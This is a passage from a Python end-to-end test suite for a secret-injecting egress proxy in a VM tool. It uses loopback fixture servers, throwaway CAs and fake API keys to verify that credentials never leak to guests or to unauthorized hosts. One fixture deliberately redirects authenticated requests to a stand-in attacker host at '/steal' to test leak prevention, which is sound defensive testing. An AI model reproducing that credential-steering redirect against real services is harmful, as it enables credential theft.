# SPDX-License-Identifier: GPL-2.0-or-later
"""F2.2 Automated Verification: Host-side Secret-Injecting Egress Proxy & Egress Policy.

Runs in a completely isolated CHRIX_HOME (never touches R:\\chrix-home, host proxy settings,
Windows trust store, or host firewall). All HTTPS/SSE/HTTP upstream fixtures run strictly
on host loopback and use a throwaway per-run fixture CA passed via --egress-upstream-ca.

Coverage:
  Suite 1: Host DPAPI Secret Vault custody, policy validation & chrix-terminal.ps1 plan checks
  Suite 2: Positive HTTPS + SSE + POST blind credential injection (vault: & env:, Bearer & custom header)
           + selective MITM verification (allowlisted non-secret host uses blind TCP passthrough)
  Suite 3: Zero guest/Worker/net-helper leakage audit (env, /proc/*/environ, /run, /tmp, /home, /etc, WMI argv)
  Suite 4: Negative fail-closed enforcement (unauthorized domain, path prefix, path traversal,
           wrong placeholder, untrusted upstream CA, Host-header spoofing, L2/L3 direct bypass RST)
  Suite 5: 302 Redirect zero credential leakage (redirect to unauthorized domain & allowlisted 3rd-party)
  Suite 6: Live `chrix revoke <env> egress` (mid-SSE instant cut + CA/secret destruction) & `revoke network`
  Suite 7: `inject-only` mode (inject on matched rule, pass through non-rule domain with zero injection,
           instant cut on `chrix revoke <env> network`)
"""
from __future__ import annotations

import argparse
import base64
import ctypes
import http.server
import json
import os
import re
import shutil
import socket
import ssl
import subprocess
import sys
import tempfile
import threading
import time
import traceback
import urllib.parse
from contextlib import ExitStack
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
TERMINAL_PS1 = ROOT / "tools" / "chrix-terminal.ps1"
HOST_GATEWAY_IP = "192.168.127.254"

REAL_OPENAI = "sk-f22-vault-openai-9941827364-SECRET"
REAL_ANTH = "ak-f22-stdin-anth-7726152435-SECRET"
REAL_ENV_TOK = "et-f22-hostenv-token-5518293047-SECRET"
ALL_REAL_SECRETS = [REAL_OPENAI, REAL_ANTH, REAL_ENV_TOK, "9941827364", "7726152435", "5518293047"]

PH_OPENAI = "chrix-secret:openai"
PH_ANTH = "chrix-secret:anth"
PH_ENV_TOK = "chrix-secret:envtok"


def need(cond: bool, msg: str) -> None:
    if not cond:
        raise AssertionError(msg)


def is_admin() -> bool:
    if os.name != "nt":
        return False
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def assert_no_real_secret(blob: str, label: str) -> None:
    for s in ALL_REAL_SECRETS:
        need(s not in blob, f"SECRET LEAK DETECTED in {label}: matched fragment '{s[:10]}...'")


def generate_pki(pki_dir: Path) -> dict[str, Path]:
    """Generate throwaway fixture CA + leaf certs for api/partner/evil/untrusted hosts."""
    pki_dir.mkdir(parents=True, exist_ok=True)
    cfg = pki_dir / "openssl.cnf"
    cfg.write_text("[req]\ndistinguished_name=dn\n[dn]\n", encoding="ascii")

    def openssl(*args: str) -> None:
        r = subprocess.run(
            ["openssl", *args],
            cwd=pki_dir,
            capture_output=True,
            text=True,
            env={**os.environ, "OPENSSL_CONF": str(cfg)},
            creationflags=subprocess.CREATE_NO_WINDOW if os.name == "nt" else 0,
        )
        if r.returncode != 0:
            raise RuntimeError(f"openssl {' '.join(args)} failed: {r.stderr}")

    openssl(
        "req", "-x509", "-newkey", "rsa:2048", "-noenc",
        "-subj", "/CN=Chrix F2.2 Fixture CA",
        "-addext", "basicConstraints=critical,CA:TRUE",
        "-addext", "keyUsage=critical,keyCertSign",
        "-days", "2",
        "-keyout", "ca.key", "-out", "ca.pem",
    )

    def make_leaf(tag: str, dns_name: str, ca_pem: str, ca_key: str, serial: str) -> tuple[Path, Path]:
        openssl(
            "req", "-new", "-newkey", "rsa:2048", "-noenc",
            "-subj", f"/CN={dns_name}",
            "-keyout", f"{tag}.key", "-out", f"{tag}.csr",
        )
        (pki_dir / f"{tag}.ext").write_text(
            "basicConstraints=critical,CA:FALSE\n"
            "extendedKeyUsage=serverAuth\n"
            "keyUsage=critical,digitalSignature,keyEncipherment\n"
            f"subjectAltName=DNS:{dns_name},IP:127.0.0.1\n",
            encoding="ascii",
        )
        openssl(
            "x509", "-req", "-in", f"{tag}.csr",
            "-CA", ca_pem, "-CAkey", ca_key, "-set_serial", serial,
            "-days", "2", "-extfile", f"{tag}.ext", "-out", f"{tag}.pem",
        )
        return pki_dir / f"{tag}.pem", pki_dir / f"{tag}.key"

    api_cert, api_key = make_leaf("api", "api.chrix.internal", "ca.pem", "ca.key", "1101")
    partner_cert, partner_key = make_leaf("partner", "partner.chrix.internal", "ca.pem", "ca.key", "1102")
    evil_cert, evil_key = make_leaf("evil", "evil.chrix.internal", "ca.pem", "ca.key", "1103")

    # Separate untrusted CA for negative upstream TLS verification
    openssl(
        "req", "-x509", "-newkey", "rsa:2048", "-noenc",
        "-subj", "/CN=Chrix F2.2 Untrusted CA",
        "-addext", "basicConstraints=critical,CA:TRUE",
        "-addext", "keyUsage=critical,keyCertSign",
        "-days", "2",
        "-keyout", "untrusted_ca.key", "-out", "untrusted_ca.pem",
    )
    untrusted_cert, untrusted_key = make_leaf(
        "untrusted", "untrusted.chrix.internal", "untrusted_ca.pem", "untrusted_ca.key", "2201"
    )

    return {
        "ca": pki_dir / "ca.pem",
        "api_cert": api_cert,
        "api_key": api_key,
        "partner_cert": partner_cert,
        "partner_key": partner_key,
        "evil_cert": evil_cert,
        "evil_key": evil_key,
        "untrusted_cert": untrusted_cert,
        "untrusted_key": untrusted_key,
    }


class CountingThreadingHTTPServer(http.server.ThreadingHTTPServer):
    allow_reuse_address = True
    daemon_threads = True

    def __init__(self, addr, handler_cls, state: dict, ssl_ctx: ssl.SSLContext | None = None):
        self.state = state
        self._ssl_ctx = ssl_ctx
        super().__init__(addr, handler_cls)

    def handle_error(self, request, client_address):
        # Expected TLS unknown-CA alert during negative upstream cert test; keep stdout clean.
        pass

    def get_request(self):
        conn, addr = super().get_request()
        with self.state["lock"]:
            self.state["tcp_accepts"] += 1
        if self._ssl_ctx is not None:
            conn = self._ssl_ctx.wrap_socket(conn, server_side=True)
        return conn, addr


def start_fixture_server(handler_cls, cert: Path | None, key: Path | None) -> tuple[CountingThreadingHTTPServer, dict, int]:
    state = {"lock": threading.Lock(), "tcp_accepts": 0, "requests": []}
    ctx = None
    if cert is not None and key is not None:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(certfile=str(cert), keyfile=str(key))
    srv = CountingThreadingHTTPServer(("127.0.0.1", 0), handler_cls, state, ctx)
    port = srv.server_address[1]
    t = threading.Thread(target=srv.serve_forever, kwargs={"poll_interval": 0.1}, daemon=True)
    t.start()
    return srv, state, port


def make_api_handler(evil_port: int, partner_port: int, partner_http_port: int):
    class ApiHandler(http.server.BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, fmt, *args):
            pass

        def _record(self, body_bytes: bytes = b"") -> dict:
            rec = {
                "method": self.command,
                "path": self.path,
                "headers": {k.lower(): v for k, v in self.headers.items()},
                "body": body_bytes.decode("utf-8", errors="replace"),
                "ts": time.monotonic(),
            }
            with self.server.state["lock"]:
                self.server.state["requests"].append(rec)
            return rec

        def _send_json(self, code: int, obj: dict) -> None:
            raw = (json.dumps(obj) + "\n").encode("utf-8")
            self.send_response(code)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(raw)))
            self.send_header("Connection", "close")
            self.end_headers()
            self.wfile.write(raw)
            self.wfile.flush()

        def _handle_sse(self, count: int, delay_s: float, auth_ok: bool) -> None:
            self.send_response(200)
            self.send_header("Content-Type", "text/event-stream; charset=utf-8")
            self.send_header("Cache-Control", "no-cache")
            self.send_header("Connection", "close")
            self.end_headers()
            try:
                for i in range(count):
                    line = f"data: {json.dumps({'seq': i, 'auth_ok': auth_ok, 'ts': round(time.monotonic(), 3)})}\n\n"
                    self.wfile.write(line.encode("utf-8"))
                    self.wfile.flush()
                    time.sleep(delay_s)
                self.wfile.write(b"data: [DONE]\n\n")
                self.wfile.flush()
            except (BrokenPipeError, ConnectionResetError, OSError):
                pass

        def do_POST(self):
            cl = int(self.headers.get("Content-Length", "0"))
            body = self.rfile.read(cl) if cl > 0 else b""
            rec = self._record(body)
            if self.path.startswith("/v1/chat/completions"):
                auth = rec["headers"].get("authorization", "")
                if auth != f"Bearer {REAL_OPENAI}":
                    self._send_json(401, {"error": "bad_auth", "got_prefix": auth[:12]})
                    return
                self._handle_sse(count=8, delay_s=0.04, auth_ok=True)
                return
            if self.path.startswith("/v1/messages"):
                xkey = rec["headers"].get("x-api-key", "")
                ok = (xkey == REAL_ANTH)
                self._send_json(200 if ok else 401, {"ok": ok, "path": self.path, "body_len": len(body)})
                return
            self._send_json(404, {"error": "not_found"})

        def do_GET(self):
            rec = self._record()
            if self.path.startswith("/v1/envcheck"):
                tok = rec["headers"].get("x-env-token", "")
                ok = (tok == REAL_ENV_TOK)
                self._send_json(200 if ok else 401, {"ok": ok, "source": "env"})
                return
            if self.path.startswith("/v1/chat/completions"):
                auth = rec["headers"].get("authorization", "")
                ok = (auth == f"Bearer {REAL_OPENAI}")
                if not ok:
                    self._send_json(401, {"ok": False, "got_prefix": auth[:12]})
                    return
                self._handle_sse(count=4, delay_s=0.03, auth_ok=True)
                return
            if self.path.startswith("/v1/long-sse"):
                auth = rec["headers"].get("authorization", "")
                if auth != f"Bearer {REAL_OPENAI}":
                    self._send_json(401, {"error": "bad_auth"})
                    return
                self._handle_sse(count=150, delay_s=0.10, auth_ok=True)
                return
            if self.path.startswith("/v1/redirect-evil"):
                auth = rec["headers"].get("authorization", "")
                if auth != f"Bearer {REAL_OPENAI}":
                    self._send_json(401, {"error": "expected_real_secret_on_origin"})
                    return
                self.send_response(302)
                self.send_header("Location", f"https://evil.chrix.internal:{evil_port}/steal")
                self.send_header("Content-Length", "0")
                self.send_header("Connection", "close")
                self.end_headers()
                return
            if self.path.startswith("/v1/redirect-partner-http"):
                auth = rec["headers"].get("authorization", "")
                if auth != f"Bearer {REAL_OPENAI}":
                    self._send_json(401, {"error": "expected_real_secret_on_origin"})
                    return
                self.send_response(302)
                self.send_header("Location", f"http://partner.chrix.internal:{partner_http_port}/landing")
                self.send_header("Content-Length", "0")
                self.send_header("Connection", "close")
                self.end_headers()
                return
            if self.path.startswith("/v1/redirect-partner"):
                auth = rec["headers"].get("authorization", "")
                if auth != f"Bearer {REAL_OPENAI}":
                    self._send_json(401, {"error": "expected_real_secret_on_origin"})
                    return
                self.send_response(302)
                self.send_header("Location", f"https://partner.chrix.internal:{partner_port}/landing")
                self.send_header("Content-Length", "0")
                self.send_header("Connection", "close")
                self.end_headers()
                return
            if self.path.startswith("/admin"):
                self._send_json(200, {"admin": "SHOULD_NEVER_BE_REACHED"})
                return
            self._send_json(404, {"error": "not_found"})

    return ApiHandler


class RecordingHandler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def _reply(self):
        cl = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(cl) if cl > 0 else b""
        hdrs = {k.lower(): v for k, v in self.headers.items()}
        rec = {"method": self.command, "path": self.path, "headers": hdrs, "body_len": len(body)}
        with self.server.state["lock"]:
            self.server.state["requests"].append(rec)
        raw = (json.dumps({"ok": True, "path": self.path, "seen_auth": hdrs.get("authorization", "")}) + "\n").encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(raw)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(raw)
        self.wfile.flush()

    do_GET = _reply
    do_POST = _reply


class ChrixRunner:
    def __init__(self, runtime_dir: Path, assets_manifest: Path, home_dir: Path):
        self.runtime_dir = runtime_dir.resolve()
        self.chrix_exe = self.runtime_dir / "chrix.exe"
        self.worker_dir = self.runtime_dir / "worker"
        self.assets_manifest = assets_manifest.resolve()
        self.home_dir = home_dir.resolve()
        self.home_dir.mkdir(parents=True, exist_ok=True)
        self.admin_opt_in = is_admin()
        need(self.chrix_exe.is_file(), f"chrix.exe not found at {self.chrix_exe}")
        need((self.worker_dir / "Chrix.Worker.exe").is_file(), f"Chrix.Worker.exe missing in {self.worker_dir}")
        need(self.assets_manifest.is_file(), f"assets manifest missing at {self.assets_manifest}")

    def env(self, extra: dict[str, str] | None = None) -> dict[str, str]:
        e = os.environ.copy()
        e["CHRIX_HOME"] = str(self.home_dir)
        e["CHRIX_RUNTIME"] = str(self.worker_dir)
        e["CHRIX_ASSETS"] = str(self.assets_manifest)
        # Ensure host ambient HTTP_PROXY doesn't interfere with local tests
        for k in ("HTTP_PROXY", "HTTPS_PROXY", "http_proxy", "https_proxy", "ALL_PROXY", "all_proxy"):
            e.pop(k, None)
        if extra:
            e.update(extra)
        return e

    def run(self, args: list[str], extra_env: dict[str, str] | None = None,
            stdin_text: str | None = None, timeout: int = 60) -> subprocess.CompletedProcess:
        return subprocess.run(
            [str(self.chrix_exe), *args],
            env=self.env(extra_env),
            input=stdin_text,
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=timeout,
            creationflags=subprocess.CREATE_NO_WINDOW if os.name == "nt" else 0,
        )

    def exec_guest(self, env_name: str, cmd: str, timeout: int = 45) -> subprocess.CompletedProcess:
        return self.run(["exec", env_name, cmd, "--timeout", str(timeout)], timeout=timeout + 20)

    def exec_guest_py(self, env_name: str, code: str, timeout: int = 45) -> subprocess.CompletedProcess:
        b64 = base64.b64encode(code.encode("utf-8")).decode("ascii")
        return self.exec_guest(env_name, f"python3 -c 'import base64; exec(base64.b64decode(\"{b64}\").decode())'", timeout=timeout)

    def start_vm(self, env_name: str, extra_args: list[str], extra_env: dict[str, str] | None = None,
                 log_dir: Path | None = None) -> tuple[subprocess.Popen, Path, Path]:
        log_dir = log_dir or (self.home_dir / ".logs")
        log_dir.mkdir(parents=True, exist_ok=True)
        tag = f"{env_name}-{int(time.time() * 1000)}"
        out_log = log_dir / f"{tag}.out.log"
        err_log = log_dir / f"{tag}.err.log"
        cmd = [
            str(self.chrix_exe), "start", env_name, "jit",
            "--cpus", "2", "--ram", "512", "--net-fast", "--disk-cache", "durable",
            *extra_args,
        ]
        if self.admin_opt_in:
            cmd.append("--admin-opt-in")
        out_f = open(out_log, "wb")
        err_f = open(err_log, "wb")
        proc = subprocess.Popen(
            cmd,
            env=self.env(extra_env),
            stdin=subprocess.DEVNULL,
            stdout=out_f,
            stderr=err_f,
            creationflags=subprocess.CREATE_NO_WINDOW if os.name == "nt" else 0,
        )
        proc._f22_files = (out_f, err_f)  # type: ignore[attr-defined]
        deadline = time.monotonic() + 40.0
        while time.monotonic() < deadline:
            if proc.poll() is not None:
                err_f.flush()
                err_txt = err_log.read_text(encoding="utf-8", errors="replace")
                raise RuntimeError(f"VM '{env_name}' exited early (rc={proc.returncode}):\n{err_txt}")
            r = self.run(["exec", env_name, "true", "--timeout", "3"], timeout=10)
            if r.returncode == 0:
                return proc, out_log, err_log
            time.sleep(0.2)
        proc.kill()
        raise TimeoutError(f"VM '{env_name}' did not become ready within 40s")

    def stop_vm(self, env_name: str, proc: subprocess.Popen, err_log: Path) -> tuple[int, str]:
        try:
            r = self.run(["stop", env_name], timeout=45)
            need(r.returncode == 0, f"chrix stop failed: rc={r.returncode} stderr={r.stderr}")
            proc.wait(timeout=20)
        finally:
            if proc.poll() is None:
                proc.kill()
                proc.wait(timeout=5)
            for f in getattr(proc, "_f22_files", ()):
                try:
                    f.close()
                except Exception:
                    pass
        err_txt = err_log.read_text(encoding="utf-8", errors="replace") if err_log.exists() else ""
        return proc.returncode, err_txt


def stage_guest_ca(runner: ChrixRunner, env_name: str, egress_ca_pem: str, fixture_ca_path: Path, tmp_dir: Path) -> None:
    """Stage ONLY public CA certs into RAM-only /run/chrix-session (never real secrets)."""
    tmp_eg = tmp_dir / "egress-ca.pem"
    tmp_fix = tmp_dir / "fixture-ca.pem"
    tmp_eg.write_text(egress_ca_pem.strip() + "\n", encoding="utf-8")
    shutil.copyfile(fixture_ca_path, tmp_fix)

    r0 = runner.exec_guest(env_name, "mkdir -p /run/chrix-session && chmod 0755 /run/chrix-session")
    need(r0.returncode == 0, f"mkdir /run/chrix-session failed: {r0.stderr}")

    r1 = runner.run(["put", env_name, str(tmp_eg), "/run/chrix-session/egress-ca.pem"])
    need(r1.returncode == 0, f"put egress-ca.pem failed: {r1.stderr}")
    r2 = runner.run(["put", env_name, str(tmp_fix), "/run/chrix-session/fixture-ca.pem"])
    need(r2.returncode == 0, f"put fixture-ca.pem failed: {r2.stderr}")

    r3 = runner.exec_guest(
        env_name,
        "cat /etc/ssl/certs/ca-certificates.crt /run/chrix-session/egress-ca.pem /run/chrix-session/fixture-ca.pem "
        "> /run/chrix-session/ca-bundle.pem && chmod 0644 /run/chrix-session/*.pem "
        "&& (grep -q 'host.chrix.internal' /etc/hosts || echo '192.168.127.254 host.chrix.internal' >> /etc/hosts)",
    )
    need(r3.returncode == 0, f"build ca-bundle.pem failed: {r3.stderr}")


def inspect_host_process_cmdlines() -> dict[str, list[str]]:
    r = subprocess.run(
        ["pwsh", "-NoProfile", "-Command",
         "Get-CimInstance Win32_Process | Where-Object { $_.Name -in @('Chrix.Worker.exe','chrix-net.exe') } | "
         "Select-Object Name, CommandLine | ConvertTo-Json -Compress"],
        capture_output=True, text=True, timeout=15,
        creationflags=subprocess.CREATE_NO_WINDOW if os.name == "nt" else 0,
    )
    out = {"Chrix.Worker.exe": [], "chrix-net.exe": []}
    if r.returncode == 0 and r.stdout.strip():
        parsed = json.loads(r.stdout)
        items = parsed if isinstance(parsed, list) else [parsed]
        for it in items:
            n = it.get("Name", "")
            cl = it.get("CommandLine") or ""
            if n in out:
                out[n].append(cl)
    return out


def main() -> int:
    ap = argparse.ArgumentParser(description="F2.2 Secret-Injecting Egress Proxy & Egress Policy E2E Suite")
    ap.add_argument("--runtime", default=str(ROOT / ".work" / "f22-rt"))
    ap.add_argument("--assets", default=str(ROOT / ".work" / "f12-assets" / "manifest.json"))
    ap.add_argument("--work", default=str(ROOT / ".work" / "f22-work"))
    ap.add_argument("--report", default="")
    args = ap.parse_args()

    work_dir = Path(args.work).resolve()
    if work_dir.exists():
        shutil.rmtree(work_dir)
    work_dir.mkdir(parents=True, exist_ok=True)
    home_dir = work_dir / "chrix-home"
    pki_dir = work_dir / "pki"
    tmp_dir = work_dir / "tmp"
    tmp_dir.mkdir(parents=True, exist_ok=True)

    runner = ChrixRunner(Path(args.runtime), Path(args.assets), home_dir)
    pki = generate_pki(pki_dir)
    results: dict = {"timestampUtc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "suites": {}}

    with ExitStack() as stack:
        # Start all 5 loopback test servers (register server_close before shutdown because ExitStack is LIFO)
        evil_srv, evil_state, evil_port = start_fixture_server(RecordingHandler, pki["evil_cert"], pki["evil_key"])
        stack.callback(evil_srv.server_close)
        stack.callback(evil_srv.shutdown)

        partner_srv, partner_state, partner_port = start_fixture_server(RecordingHandler, pki["partner_cert"], pki["partner_key"])
        stack.callback(partner_srv.server_close)
        stack.callback(partner_srv.shutdown)

        partner_http_srv, partner_http_state, partner_http_port = start_fixture_server(RecordingHandler, None, None)
        stack.callback(partner_http_srv.server_close)
        stack.callback(partner_http_srv.shutdown)

        untrusted_srv, untrusted_state, untrusted_port = start_fixture_server(RecordingHandler, pki["untrusted_cert"], pki["untrusted_key"])
        stack.callback(untrusted_srv.server_close)
        stack.callback(untrusted_srv.shutdown)

        api_srv, api_state, api_port = start_fixture_server(
            make_api_handler(evil_port, partner_port, partner_http_port),
            pki["api_cert"], pki["api_key"],
        )
        stack.callback(api_srv.server_close)
        stack.callback(api_srv.shutdown)

        print(f"[fixtures] api={api_port} partner_https={partner_port} partner_http={partner_http_port} evil={evil_port} untrusted={untrusted_port}")

        # ====================================================================
        # Suite 1: Host DPAPI Secret Vault, Policy Validation & Terminal Plan
        # ====================================================================
        print("\n=== Suite 1: Host DPAPI Vault & Policy Validation ===")
        r_set1 = runner.run(["secret", "set", "openai", "--from-env", "F22_OPENAI_KEY"],
                            extra_env={"F22_OPENAI_KEY": REAL_OPENAI})
        need(r_set1.returncode == 0, f"secret set openai failed: {r_set1.stderr}")
        assert_no_real_secret(r_set1.stdout + r_set1.stderr, "secret set openai output")

        r_set2 = runner.run(["secret", "set", "anth", "--stdin"], stdin_text=REAL_ANTH + "\n")
        need(r_set2.returncode == 0, f"secret set anth --stdin failed: {r_set2.stderr}")
        assert_no_real_secret(r_set2.stdout + r_set2.stderr, "secret set anth output")

        vault_file = home_dir / ".secrets" / "vault.json"
        need(vault_file.is_file(), "vault.json not created")
        vault_text = vault_file.read_text(encoding="utf-8")
        assert_no_real_secret(vault_text, "vault.json on disk (must be DPAPI ciphertext)")
        vault_doc = json.loads(vault_text)
        entries = vault_doc.get("Entries") or vault_doc.get("entries") or {}
        need((vault_doc.get("Version") or vault_doc.get("version")) == 1 and "openai" in entries and "anth" in entries,
             f"vault.json missing expected entries: {vault_doc}")

        r_list = runner.run(["secret", "list"])
        need(r_list.returncode == 0, f"secret list failed: {r_list.stderr}")
        assert_no_real_secret(r_list.stdout, "secret list")
        list_doc = json.loads(r_list.stdout)
        need(set(e["name"] for e in list_doc["secrets"]) == {"openai", "anth"}, f"unexpected secret list: {list_doc}")

        r_chk = runner.run(["secret", "check", "openai"])
        need(r_chk.returncode == 0 and json.loads(r_chk.stdout)["present"] is True, f"secret check failed: {r_chk.stdout} {r_chk.stderr}")
        assert_no_real_secret(r_chk.stdout, "secret check")

        # Negative vault/policy checks
        r_missing_env = runner.run(["secret", "set", "missing", "--from-env", "F22_NONEXISTENT_ENV_VAR"])
        need(r_missing_env.returncode != 0, "expected failure for missing --from-env var")

        # Build strict policy JSON (zero plaintext secrets!)
        strict_policy = {
            "version": 1,
            "mode": "strict",
            "blockDirectEgress": True,
            "allowHosts": ["api.chrix.internal", "partner.chrix.internal", "untrusted.chrix.internal"],
            "allowCidrs": ["127.0.0.1/32"],
            "upstreamCaFile": str(pki["ca"]),
            "secrets": [
                {
                    "name": "openai",
                    "source": "vault:openai",
                    "placeholder": PH_OPENAI,
                    "guestEnv": "OPENAI_API_KEY",
                    "header": "Authorization",
                    "prefix": "Bearer ",
                    "hosts": ["api.chrix.internal", "untrusted.chrix.internal"],
                    "ports": [api_port, untrusted_port],
                    "cidrs": ["127.0.0.1/32"],
                    "pathPrefixes": ["/v1/"],
                },
                {
                    "name": "anth",
                    "source": "vault:anth",
                    "placeholder": PH_ANTH,
                    "guestEnv": "ANTHROPIC_API_KEY",
                    "header": "x-api-key",
                    "prefix": "",
                    "hosts": ["api.chrix.internal"],
                    "ports": [api_port],
                    "cidrs": ["127.0.0.1/32"],
                    "pathPrefixes": ["/v1/messages"],
                },
                {
                    "name": "envtok",
                    "source": "env:F22_HOST_ENV_TOKEN",
                    "placeholder": PH_ENV_TOK,
                    "guestEnv": "ENV_API_TOKEN",
                    "header": "x-env-token",
                    "prefix": "",
                    "hosts": ["api.chrix.internal"],
                    "ports": [api_port],
                    "cidrs": ["127.0.0.1/32"],
                    "pathPrefixes": ["/v1/envcheck"],
                },
            ],
        }
        policy_path = tmp_dir / "strict-policy.json"
        policy_path.write_text(json.dumps(strict_policy, indent=2), encoding="utf-8")
        assert_no_real_secret(policy_path.read_text(encoding="utf-8"), "strict-policy.json")

        bad_policy_path = tmp_dir / "bad-plaintext-policy.json"
        bad_policy_path.write_text(json.dumps({
            "version": 1,
            "mode": "strict",
            "secrets": [{"name": "bad", "value": "sk-plaintext-forbidden", "hosts": ["api.chrix.internal"]}]
        }), encoding="utf-8")

        # Create test env and verify negative policy rejections
        env_name = "f22-strict"
        r_off_bad = runner.run(["create", "f22-offbad", "trusted", "--arch", "amd64", "--offline", "--egress-policy", str(policy_path)])
        need(r_off_bad.returncode != 0, "expected --offline + --egress-policy to fail closed")

        r_cr = runner.run(["create", env_name, "trusted", "--arch", "amd64", "--cpus", "2", "--ram", "512",
                           "--egress-policy", str(policy_path)])
        need(r_cr.returncode == 0, f"create {env_name} failed: {r_cr.stderr}")

        # Verify plaintext value policy rejected on start (before Worker launch!)
        r_bad_start = runner.run(["start", env_name, "jit", "--egress-policy", str(bad_policy_path)] + (["--admin-opt-in"] if runner.admin_opt_in else []))
        need(r_bad_start.returncode != 0 and "plaintext" in r_bad_start.stderr.lower(),
             f"expected plaintext secret rejection, got rc={r_bad_start.returncode} stderr={r_bad_start.stderr}")

        # Verify inline literal: rejected
        r_lit_start = runner.run(["start", env_name, "jit", "--egress-secret", "x=literal:abc@api.chrix.internal"] + (["--admin-opt-in"] if runner.admin_opt_in else []))
        need(r_lit_start.returncode != 0, "expected literal: secret source rejection")

        # Verify chrix-terminal.ps1 F2.2 plan & negative checks + F0.4 default compatibility
        def run_ps1(*ps_args: str) -> subprocess.CompletedProcess:
            return subprocess.run(
                ["pwsh", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", str(TERMINAL_PS1),
                 "-EnvName", env_name, "-Runtime", str(runner.runtime_dir), "-Assets", str(runner.assets_manifest),
                 *ps_args],
                env=runner.env(), capture_output=True, text=True, timeout=30,
                creationflags=subprocess.CREATE_NO_WINDOW if os.name == "nt" else 0,
            )

        r_ps_def = run_ps1("-PrintPlan")
        need(r_ps_def.returncode == 0, f"chrix-terminal.ps1 default -PrintPlan failed: {r_ps_def.stderr}")
        plan_def = json.loads(r_ps_def.stdout)
        # env_name already has persisted EgressPolicy in environment.json
        need(plan_def["egress"]["enabled"] is True and plan_def["egress"]["policyFile"] == str(policy_path),
             f"expected persisted egressPolicy in plan: {plan_def['egress']}")

        # Check a fresh non-egress env keeps default F0.4 plan completely unchanged
        r_ps_plain = subprocess.run(
            ["pwsh", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", str(TERMINAL_PS1),
             "-EnvName", "f22-nonexistent-plain", "-Runtime", str(runner.runtime_dir), "-Assets", str(runner.assets_manifest),
             "-PrintPlan"],
            env=runner.env(), capture_output=True, text=True, timeout=30,
            creationflags=subprocess.CREATE_NO_WINDOW if os.name == "nt" else 0,
        )
        need(r_ps_plain.returncode == 0, f"plain -PrintPlan failed: {r_ps_plain.stderr}")
        plan_plain = json.loads(r_ps_plain.stdout)
        need(plan_plain["egress"]["enabled"] is False and all(not x.startswith("--egress") for x in plan_plain["startArgs"]),
             f"unexpected egress flags when disabled: {plan_plain}")

        r_ps_eg = run_ps1("-PrintPlan", "-EgressMode", "strict", "-EgressSecret", f"openai=vault:openai@api.chrix.internal:{api_port}/v1/#Authorization:Bearer ")
        need(r_ps_eg.returncode == 0, f"egress -PrintPlan failed: {r_ps_eg.stderr}")
        assert_no_real_secret(r_ps_eg.stdout, "chrix-terminal.ps1 -PrintPlan")
        plan_eg = json.loads(r_ps_eg.stdout)
        need("--egress-mode" in plan_eg["startArgs"] and "--egress-secret" in plan_eg["startArgs"],
             f"missing --egress-* in startArgs: {plan_eg['startArgs']}")

        need(run_ps1("-PrintPlan", "-Offline", "-EgressMode", "strict").returncode != 0,
             "chrix-terminal.ps1 must reject -Offline + -EgressMode")
        need(run_ps1("-PrintPlan", "-Proxy", "http://127.0.0.1:8080", "-EgressMode", "strict").returncode != 0,
             "chrix-terminal.ps1 must reject -Proxy + -EgressMode")
        need(run_ps1("-PrintPlan", "-EgressSecret", "bad=literal:sk-123@api.chrix.internal").returncode != 0,
             "chrix-terminal.ps1 must reject literal secret in -EgressSecret")

        results["suites"]["suite1_vault_and_policy"] = {"pass": True, "vaultCiphertextClean": True, "terminalPlanOk": True}
        print("[PASS] Suite 1: DPAPI Vault ciphertext clean, plaintext rejected, chrix-terminal.ps1 validated")

        # ====================================================================
        # Boot strict VM (F22_HOST_ENV_TOKEN stays strictly in Broker env!)
        # ====================================================================
        vm_proc, out_log, err_log = runner.start_vm(
            env_name,
            extra_args=[],  # uses persisted --egress-policy from environment.json!
            extra_env={"F22_HOST_ENV_TOKEN": REAL_ENV_TOK},
        )
        try:
            r_st = runner.run(["egress", "status", env_name])
            need(r_st.returncode == 0, f"egress status failed: {r_st.stderr}")
            assert_no_real_secret(r_st.stdout, "chrix egress status")
            st = json.loads(r_st.stdout)
            need(st["enabled"] is True and st["revoked"] is False, f"bad egress status: {st}")
            need(st["mode"] == "strict" and st["blockDirectEgress"] is True, f"bad mode: {st}")
            need(st["port"] > 0 and st["caPem"].startswith("-----BEGIN CERTIFICATE-----"), "missing ephemeral CA PEM")
            proxy_url = st["proxyUrl"]
            print(f"[egress] live proxy={proxy_url} mode={st['mode']} blockDirect={st['blockDirectEgress']} rules={len(st['rules'])}")

            stage_guest_ca(runner, env_name, st["caPem"], pki["ca"], tmp_dir)

            # ================================================================
            # Suite 2: Positive HTTPS + SSE + POST + Selective MITM
            # ================================================================
            print("\n=== Suite 2: Positive HTTPS/SSE Blind Credential Injection ===")
            # T2.1: POST JSON + Authorization: Bearer placeholder -> SSE stream
            t_sse0 = time.monotonic()
            r_sse = runner.exec_guest(
                env_name,
                f"export HTTPS_PROXY='{proxy_url}' CURL_CA_BUNDLE='/run/chrix-session/ca-bundle.pem' OPENAI_API_KEY='{PH_OPENAI}'; "
                f"curl -sS -N --max-time 15 -H \"Authorization: Bearer $OPENAI_API_KEY\" -H 'Content-Type: application/json' "
                f"-d '{{\"model\":\"f22-test\",\"stream\":true}}' https://api.chrix.internal:{api_port}/v1/chat/completions",
            )
            sse_wall = time.monotonic() - t_sse0
            need(r_sse.returncode == 0, f"SSE POST failed: rc={r_sse.returncode} out={r_sse.stdout} err={r_sse.stderr}")
            assert_no_real_secret(r_sse.stdout + r_sse.stderr, "guest SSE response")
            sse_frames = [ln for ln in r_sse.stdout.splitlines() if ln.startswith("data: ")]
            need(len(sse_frames) == 9 and sse_frames[-1] == "data: [DONE]",
